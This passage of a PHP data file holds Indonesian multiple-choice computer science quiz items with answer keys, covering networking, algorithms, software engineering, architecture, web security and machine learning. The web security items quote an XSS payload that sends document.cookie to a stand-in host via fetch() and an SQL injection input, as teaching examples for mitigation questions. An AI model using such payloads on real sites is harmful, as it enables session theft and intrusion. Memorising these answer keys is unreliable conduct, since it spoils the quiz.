                'pertanyaan' => 'Administrator jaringan kampus mengonfigurasi firewall pada server database agar hanya menerima koneksi masuk pada port `5432` dari IP server aplikasi web internal dan memblokir seluruh akses port tersebut dari internet publik. Jenis kontrol yang diterapkan firewall tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Penyaringan lalu lintas jaringan (packet/port filtering) berdasarkan alamat IP sumber dan port tujuan',
                    'b' => 'Kompresi data otomatis pada seluruh tabel basis data relasional',
                    'c' => 'Pembagian beban CPU antar server menggunakan algoritma round-robin',
                    'd' => 'Penerjemahan nama domain menjadi alamat MAC fisik perangkat',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. Enkripsi dasar
            [
                'pertanyaan' => 'Perbedaan mendasar antara enkripsi simetris (seperti AES) dan enkripsi asimetris (seperti RSA) adalah ...',
                'pilihan' => [
                    'a' => 'Enkripsi simetris bersifat satu arah dan tidak dapat didekripsi kembali menjadi plaintext',
                    'b' => 'Enkripsi simetris memakai satu kunci yang sama untuk enkripsi dan dekripsi, sedangkan asimetris memakai pasangan kunci publik dan privat',
                    'c' => 'Enkripsi asimetris jauh lebih cepat untuk mengenkripsi file berukuran gigabyte dibandingkan AES',
                    'd' => 'Enkripsi simetris hanya dapat digunakan untuk tanda tangan digital tanpa kerahasiaan data',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Authentication dan Authorization
            [
                'pertanyaan' => 'Seorang mahasiswa berhasil masuk ke sistem menggunakan NIM dan kata sandi yang benar, namun saat mencoba mengakses endpoint `/api/admin/hapus-matkul` ia menerima respons `403 Forbidden`. Tahap yang berhasil dan tahap yang menolak permintaan tersebut berturut-turut adalah ...',
                'pilihan' => [
                    'a' => 'Authorization berhasil, Authentication menolak',
                    'b' => 'Enkripsi berhasil, Decryption menolak',
                    'c' => 'Authentication berhasil, Authorization menolak',
                    'd' => 'Routing berhasil, Switching menolak',
                ],
                'kunci_jawaban' => 'c',
            ],
        ],
    ],

    'Sulit' => [
        'Level 1' => [
            // 1. Kompleksitas waktu dan ruang
            [
                'pertanyaan' => 'Sebuah algoritma memproses array berukuran `n` dengan menyimpan frekuensi kemunculan setiap elemen ke dalam hash table, lalu melakukan satu kali iterasi lagi untuk mencari elemen unik pertama. Jika setiap operasi hash table rata-rata `O(1)`, kompleksitas waktu dan ruang algoritma tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Waktu O(n²) dan Ruang O(1)',
                    'b' => 'Waktu O(n log n) dan Ruang O(log n)',
                    'c' => 'Waktu O(n) dan Ruang O(n)',
                    'd' => 'Waktu O(1) dan Ruang O(n²)',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 2. Big O, Big Theta, dan Big Omega
            [
                'pertanyaan' => 'Dalam analisis asimtotik algoritma, fungsi waktu eksekusi `T(n) = 3n² + 5n + 10` memenuhi batas atas sekaligus batas bawah yang ketat pada pertumbuhan kuadratik. Notasi yang paling akurat menggambarkan batas ketat (tight bound) tersebut adalah ...',
                'pilihan' => [
                    'a' => 'T(n) = Θ(n²), karena dibatasi secara asimtotik dari atas dan bawah oleh konstanta kali n²',
                    'b' => 'T(n) = O(n), karena suku linear 5n mendominasi saat n menuju tak hingga',
                    'c' => 'T(n) = Ω(n³), karena algoritma selalu berjalan minimal kubik untuk semua masukan',
                    'd' => 'T(n) = Θ(1), karena konstanta 10 menentukan kompleksitas akhir',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 3. Recursive Algorithm
            [
                'pertanyaan' => 'Fungsi rekursif `fib(n)` menghitung bilangan Fibonacci ke-`n` secara naif dengan memanggil `fib(n-1) + fib(n-2)` tanpa memoization. Mengapa waktu eksekusinya tumbuh eksponensial `O(2ⁿ)` dan berisiko stack overflow pada `n` besar?',
                'pilihan' => [
                    'a' => 'Karena setiap pemanggilan memecah masalah menjadi setengah ukuran tanpa tumpang tindih',
                    'b' => 'Karena terjadi overlapping subproblems yang dihitung berulang kali dan setiap pemanggilan menambah frame pada call stack',
                    'c' => 'Karena rekursi selalu menggunakan memori heap lebih besar daripada array statis',
                    'd' => 'Karena kondisi dasar (base case) pada Fibonacci tidak pernah bisa dievaluasi oleh CPU',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 4. Divide and Conquer
            [
                'pertanyaan' => 'Merge Sort membagi array berukuran `n` menjadi dua bagian berukuran `n/2`, mengurutkan keduanya secara rekursif, lalu menggabungkannya dalam waktu `O(n)`. Berdasarkan relasi rekurensi `T(n) = 2T(n/2) + O(n)`, kompleksitas waktu Merge Sort adalah ...',
                'pilihan' => [
                    'a' => 'O(n)',
                    'b' => 'O(n log n)',
                    'c' => 'O(n²)',
                    'd' => 'O(log n)',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Dynamic Programming
            [
                'pertanyaan' => 'Dua syarat utama agar suatu permasalahan optimasi dapat diselesaikan secara efektif menggunakan pendekatan Dynamic Programming dibandingkan Divide and Conquer biasa adalah ...',
                'pilihan' => [
                    'a' => 'Optimal substructure dan overlapping subproblems',
                    'b' => 'Randomisasi input dan struktur data graf tak berarah',
                    'c' => 'Greedy choice tunggal dan ketiadaan base case',
                    'd' => 'Pengurutan awal O(n²) dan penggunaan pointer ganda',
                ],
                'kunci_jawaban' => 'a',
            ],
        ],
        'Level 2' => [
            // 1. Software Development Life Cycle
            [
                'pertanyaan' => 'Sebuah startup membangun platform edtech dengan kebutuhan fitur yang sering berubah berdasarkan umpan balik pengguna setiap dua minggu. Model SDLC yang paling sesuai dibandingkan Waterfall murni adalah ...',
                'pilihan' => [
                    'a' => 'Waterfall, karena seluruh spesifikasi wajib dikunci di awal sebelum satu baris kode ditulis',
                    'b' => 'Agile (Scrum), karena mendukung pengembangan iteratif, rilis bertahap, dan adaptasi cepat terhadap perubahan kebutuhan',
                    'c' => 'Big Bang Model, karena tidak memerlukan perencanaan maupun pengujian formal',
                    'd' => 'V-Model kaku, karena pengujian baru boleh dirancang setelah proyek selesai 100%',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Design Pattern
            [
                'pertanyaan' => 'Dalam sistem pembayaran e-commerce, pemilihan metode kalkulasi biaya kirim (JNE, SiCepat, Instant) perlu diganti secara dinamis saat runtime tanpa menumpuk banyak blok `if-else` di kelas `Order`. Design pattern yang paling tepat diterapkan adalah ...',
                'pilihan' => [
                    'a' => 'Singleton Pattern',
                    'b' => 'Strategy Pattern',
                    'c' => 'Prototype Pattern',
                    'd' => 'Memento Pattern',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. SOLID Principles
            [
                'pertanyaan' => 'Sebuah kelas `InvoiceProcessor` menangani sekaligus perhitungan total harga, penyimpanan ke database MySQL, dan pengiriman email PDF ke pelanggan. Prinsip SOLID yang dilanggar oleh desain kelas tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Single Responsibility Principle (SRP), karena kelas memiliki lebih dari satu alasan untuk berubah',
                    'b' => 'Liskov Substitution Principle (LSP), karena tidak memiliki kelas turunan',
                    'c' => 'Interface Segregation Principle (ISP), karena terlalu banyak menggunakan interface kecil',
                    'd' => 'Dependency Inversion Principle (DIP), karena memakai terlalu banyak dependency injection',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. Software Testing
            [
                'pertanyaan' => 'Seorang engineer menulis pengujian otomatis untuk memverifikasi fungsi `hitungDiskon()` secara terisolasi menggunakan mock object, lalu menulis pengujian lain untuk memastikan API endpoint `/checkout` bekerja benar bersama database dan payment gateway sandbox. Kedua jenis pengujian tersebut berturut-turut adalah ...',
                'pilihan' => [
                    'a' => 'Load Testing dan Penetration Testing',
                    'b' => 'Regression Testing dan Acceptance Testing',
                    'c' => 'Unit Testing dan Integration Testing',
                    'd' => 'Smoke Testing dan Usability Testing',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 5. Version Control dan Git Workflow
            [
                'pertanyaan' => 'Dalam alur kerja Git tim, seorang developer mengerjakan fitur baru di branch `feature/quiz` sementara `main` telah menerima beberapa commit baru dari rekan setim. Sebelum membuat Pull Request, ia ingin memindahkan dasar branch fiturnya ke commit terbaru `main` agar riwayat commit tetap linear dan bersih. Perintah Git yang tepat adalah ...',
                'pilihan' => [
                    'a' => 'git reset --hard HEAD~3',
                    'b' => 'git rebase main',
                    'c' => 'git branch -D main',
                    'd' => 'git stash drop',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 3' => [
            // 1. Client-Server Architecture
            [
                'pertanyaan' => 'Dalam arsitektur Client-Server berskala besar, mengapa pemisahan pemrosesan logika bisnis dan akses database di sisi server lebih disukai daripada membiarkan aplikasi klien terhubung langsung ke database?',
                'pilihan' => [
                    'a' => 'Agar setiap klien dapat menjalankan perintah DROP TABLE secara bebas',
                    'b' => 'Untuk sentralisasi keamanan, validasi aturan bisnis, manajemen koneksi (connection pooling), dan kemudahan pembaruan logika tanpa merilis ulang klien',
                    'c' => 'Karena protokol TCP/IP tidak mengizinkan perangkat klien mengirim query SQL',
                    'd' => 'Untuk memaksa klien menyimpan seluruh salinan tabel database di local storage',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Microservices
            [
                'pertanyaan' => 'Sebuah sistem e-commerce bermigrasi dari arsitektur monolitik ke microservices dengan memisahkan service Auth, Catalog, dan Order beserta database masing-masing. Tantangan baru yang muncul akibat pemisahan tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Tidak lagi memungkinkan penggunaan container seperti Docker pada server',
                    'b' => 'Kompleksitas komunikasi jaringan antar service, konsistensi data terdistribusi (eventual consistency), dan kebutuhan distributed tracing',
                    'c' => 'Seluruh service wajib ditulis menggunakan bahasa pemrograman dan framework yang identik',
                    'd' => 'Ukuran kode pada masing-masing service menjadi jauh lebih besar daripada sistem monolitik',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 3. Load Balancing
            [
                'pertanyaan' => 'Sebuah aplikasi web memiliki tiga instance server identik di belakang Load Balancer. Jika beban komputasi setiap request bervariasi sangat drastis (ada yang 10 ms dan ada yang 3 detik), algoritma load balancing yang paling adil menghindari penumpukan antrean pada satu server adalah ...',
                'pilihan' => [
                    'a' => 'Least Connections, karena mengarahkan request baru ke server dengan jumlah koneksi aktif paling sedikit',
                    'b' => 'Static IP Hash, karena selalu mengarahkan semua pengguna dari satu kota ke server pertama saja',
                    'c' => 'Strict Round Robin tanpa health check, karena membagi rata jumlah request tanpa melihat beban aktif',
                    'd' => 'Random Selection, karena mengabaikan status kesehatan setiap server tujuan',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. Scalability dan Availability
            [
                'pertanyaan' => 'Saat terjadi lonjakan trafik 10x lipat pada masa pendaftaran kuliah online, tim infrastruktur menambah jumlah instance server aplikasi secara otomatis menggunakan auto-scaling group alih-alih mengganti satu server dengan CPU lebih besar. Strategi ini disebut ...',
                'pilihan' => [
                    'a' => 'Vertical scaling (scale up), yang tidak memiliki batas kapasitas perangkat keras',
                    'b' => 'Horizontal scaling (scale out), yang meningkatkan kapasitas sekaligus menghindari single point of failure',
                    'c' => 'Cold backup, yang mematikan seluruh server selama proses lonjakan trafik',
                    'd' => 'Data sharding statis pada sisi browser pengguna',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Distributed Database
            [
                'pertanyaan' => 'Menurut Teorema CAP dalam sistem basis data terdistribusi, ketika terjadi partisi jaringan (Network Partition) antar node database di dua wilayah berbeda, sistem harus memilih trade-off antara ...',
                'pilihan' => [
                    'a' => 'Compression dan Authentication',
                    'b' => 'Consistency (setiap pembacaan mengembalikan data terbaru) dan Availability (setiap request tetap mendapat respons non-error)',
                    'c' => 'Normalization dan Denormalization',
                    'd' => 'Latency dan Bandwidth fisik kabel serat optik',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 4' => [
            // 1. SQL Injection
            [
                'pertanyaan' => 'Sebuah kode backend menyusun kueri dengan penggabungan string langsung: `"SELECT * FROM users WHERE email = \'" + $email + "\'"`. Penyerang memasukkan input `\' OR \'1\'=\'1`. Cara mitigasi paling efektif untuk mencegah celah SQL Injection tersebut adalah ...',
                'pilihan' => [
                    'a' => 'Menggunakan Prepared Statements (parameterized queries) sehingga input diperlakukan murni sebagai data, bukan kode SQL',
                    'b' => 'Menyembunyikan kotak input email menggunakan atribut CSS `display: none`',
                    'c' => 'Mengubah metode formulir HTML dari POST menjadi GET',
                    'd' => 'Menghapus seluruh karakter spasi dari password pengguna sebelum disimpan',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 2. Cross-Site Scripting (XSS)
            [
                'pertanyaan' => 'Seorang pengguna menyisipkan tag `<script>fetch("https://evil.test?c="+document.cookie)</script>` pada kolom komentar forum, lalu skrip tersebut dieksekusi di browser setiap pengunjung lain yang membuka halaman itu. Jenis serangan dan mitigasi utamanya adalah ...',
                'pilihan' => [
                    'a' => 'Stored XSS; dimitigasi dengan context-aware output escaping/encoding serta penerapan Content Security Policy (CSP)',
                    'b' => 'Reflected CSRF; dimitigasi dengan mengganti nama tabel komentar di database',
                    'c' => 'Brute Force; dimitigasi dengan menambah indeks pada kolom komentar',
                    'd' => 'Man-in-the-Middle; dimitigasi dengan menonaktifkan JavaScript pada server backend',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 3. Cross-Site Request Forgery (CSRF)
            [
                'pertanyaan' => 'Korban yang sedang login di situs perbankan mengunjungi situs berbahaya yang diam-diam mengirimkan form POST tersembunyi ke endpoint transfer bank, memanfaatkan cookie sesi korban yang otomatis terkirim oleh browser. Mekanisme pertahanan standar terhadap serangan CSRF ini adalah ...',
                'pilihan' => [
                    'a' => 'Menyertakan anti-CSRF token unik yang sulit ditebak pada setiap form/request pengubah state serta menggunakan atribut cookie `SameSite`',
                    'b' => 'Mengizinkan CORS `Access-Control-Allow-Origin: *` pada seluruh endpoint perbankan',
                    'c' => 'Menghapus protokol HTTPS agar browser tidak menyimpan cache halaman',
                    'd' => 'Menyimpan password korban di dalam `localStorage` tanpa enkripsi',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 4. Hashing dan Encryption
            [
                'pertanyaan' => 'Mengapa penyimpanan kata sandi pengguna di database wajib menggunakan algoritma hashing adaptif dengan salt (seperti Argon2id atau bcrypt) dan bukan enkripsi AES atau hash cepat seperti MD5?',
                'pilihan' => [
                    'a' => 'Karena enkripsi AES tidak dapat digunakan untuk tipe data string di database relasional',
                    'b' => 'Karena hashing bersifat satu arah, salt mencegah serangan rainbow table untuk password identik, dan cost factor memperlambat brute-force',
                    'c' => 'Karena MD5 menghasilkan output yang terlalu panjang sehingga melebihi kapasitas kolom VARCHAR',
                    'd' => 'Karena bcrypt memungkinkan admin melihat kembali password asli pengguna saat lupa sandi',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 5. Public Key Infrastructure dan Digital Signature
            [
                'pertanyaan' => 'Dalam Public Key Infrastructure (PKI), sebuah dokumen kontrak digital ditandatangani menggunakan Digital Signature oleh pengirim. Bagaimana penerima memastikan bahwa dokumen benar berasal dari pengirim dan isinya tidak diubah selama pengiriman?',
                'pilihan' => [
                    'a' => 'Pengirim mengenkripsi seluruh dokumen dengan kunci publiknya sendiri, lalu penerima mendekripsinya dengan kunci publik pengirim',
                    'b' => 'Pengirim menandatangani hash dokumen dengan kunci privatnya, lalu penerima memverifikasi tanda tangan tersebut menggunakan kunci publik pengirim yang tervalidasi sertifikat CA',
                    'c' => 'Penerima meminta Certificate Authority mengirimkan kunci privat pengirim melalui email terpisah',
                    'd' => 'Pengirim menyisipkan alamat MAC laptopnya ke dalam metadata file PDF',
                ],
                'kunci_jawaban' => 'b',
            ],
        ],
        'Level 5' => [
            // 1. Supervised dan Unsupervised Learning
            [
                'pertanyaan' => 'Sebuah tim data science memiliki data transaksi pelanggan tanpa label kategori, lalu ingin mengelompokkan pelanggan ke dalam beberapa segmen perilaku belanja yang mirip. Pendekatan dan algoritma yang paling sesuai adalah ...',
                'pilihan' => [
                    'a' => 'Supervised Learning menggunakan Logistic Regression',
                    'b' => 'Unsupervised Learning menggunakan K-Means Clustering',
                    'c' => 'Supervised Learning menggunakan Support Vector Machine',
                    'd' => 'Reinforcement Learning menggunakan Linear Regression',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 2. Classification dan Regression
            [
                'pertanyaan' => 'Perbedaan utama antara tugas Classification dan Regression dalam Supervised Learning terlihat dari karakteristik target keluarannya, yaitu ...',
                'pilihan' => [
                    'a' => 'Classification memprediksi nilai numerik kontinu (seperti harga rumah), sedangkan Regression memprediksi label kelas diskrit',
                    'b' => 'Classification tidak memerlukan data latih berlabel, sedangkan Regression selalu membutuhkannya',
                    'c' => 'Classification memprediksi label kategori diskrit (seperti spam/bukan spam), sedangkan Regression memprediksi nilai numerik kontinu',
                    'd' => 'Classification hanya dapat memakai satu fitur input, sedangkan Regression wajib memakai ribuan fitur',
                ],
                'kunci_jawaban' => 'c',
            ],
            // 3. Overfitting dan Underfitting
            [
                'pertanyaan' => 'Sebuah model Decision Tree yang sangat dalam memperoleh akurasi 99,5% pada data training, namun akurasinya anjlok menjadi 61% pada data validation/test. Kondisi ini menunjukkan model mengalami ...',
                'pilihan' => [
                    'a' => 'Underfitting (high bias), yang dapat diatasi dengan menambah kedalaman pohon lebih besar lagi',
                    'b' => 'Overfitting (high variance), karena model menghafal noise data latih; dapat dikurangi dengan pruning, regularisasi, atau menambah data latih',
                    'c' => 'Data leakage sempurna, karena akurasi data test lebih tinggi daripada data training',
                    'd' => 'Konvergensi optimal, karena selisih error training dan test tidak memengaruhi generalisasi',
                ],
                'kunci_jawaban' => 'b',
            ],
            // 4. Neural Network
            [
                'pertanyaan' => 'Dalam arsitektur Artificial Neural Network (ANN), apa yang terjadi apabila seluruh hidden layer hanya menggunakan fungsi aktivasi linear tanpa fungsi non-linear seperti ReLU atau Sigmoid?',
                'pilihan' => [
                    'a' => 'Kombinasi beberapa lapisan linear tetap setara dengan satu transformasi linear tunggal sehingga jaringan gagal mempelajari pola kompleks non-linear',
                    'b' => 'Proses backpropagation otomatis berhenti karena turunan fungsi linear selalu bernilai tak hingga',
                    'c' => 'Jumlah parameter bobot di setiap lapisan meningkat secara eksponensial',
                    'd' => 'Jaringan saraf tiruan berubah menjadi algoritma K-Nearest Neighbors secara otomatis',
                ],
                'kunci_jawaban' => 'a',
            ],
            // 5. Evaluasi model Machine Learning
            [
                'pertanyaan' => 'Pada dataset deteksi penipuan transaksi kartu kredit yang sangat tidak seimbang (99% transaksi normal, 1% penipuan), mengapa metrik Accuracy saja dapat menyesatkan dan metrik apa yang lebih informatif digunakan?',
                'pilihan' => [
                    'a' => 'Karena model yang selalu menebak "normal" sudah mencapai akurasi 99% padahal gagal mendeteksi satu pun penipuan; metrik Precision, Recall, dan F1-Score jauh lebih informatif',
                    'b' => 'Karena Accuracy hanya dapat dihitung untuk masalah Regression dan tidak berlaku pada Classification',
                    'c' => 'Karena Mean Squared Error (MSE) adalah satu-satunya metrik yang valid untuk klasifikasi biner',
                    'd' => 'Karena Precision mengukur jumlah total baris dataset tanpa memedulikan prediksi benar atau salah',
                ],
                'kunci_jawaban' => 'a',
            ],
        ],
    ],
];
